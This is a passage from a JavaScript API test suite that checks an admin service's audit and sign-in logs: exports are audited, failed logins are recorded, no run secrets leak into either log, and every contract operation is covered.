  assert.ok((await call(root, "listAuditLogs", { query: { action: "audit.export" }, expect: 200 })).body.items.length >= 1, "the export is itself audited");
  const logins = (await call(root, "listLoginLogs", { query: { subject_type: "admin", result: "failure" }, expect: 200 })).body;
  assert.ok(logins.items.some((l) => l.login_name === "nobody.here"));
});

test("no secret of this run appears in the audit log or the sign-in log", async () => {
  const secrets = [state.root.password, state.root.secret, made.flow.password, made.flow.secret, ...made.flow.recoveryCodes, xui.syncToken, xui.adminToken, legacy.syncToken];
  let cursor;
  let entries = 0;
  do {
    const page = (await call(root, "listAuditLogs", { query: { page_size: 100, cursor }, expect: 200 })).body;
    const text = JSON.stringify(page.items);
    for (const secret of secrets) assert.ok(!text.includes(secret), "a secret appears in the audit log");
    entries += page.items.length;
    cursor = page.next_cursor;
  } while (cursor);
  assert.ok(entries > 20, "the audit log was read");
  const logins = JSON.stringify((await call(root, "listLoginLogs", { query: { page_size: 100 }, expect: 200 })).body.items);
  for (const secret of [...secrets, "not-the-password"]) assert.ok(!logins.includes(secret), "a secret appears in the sign-in log");
});

test("every operation of the contract answered with a success response in this run", () => {
  const missing = contract.operations.map((o) => o.id).filter((id) => !covered.has(id));
  assert.deepEqual(missing, [], `operations of the contract that no test here covers: ${missing.join(", ")}`);
  assert.equal(covered.size, contract.operations.length);
});
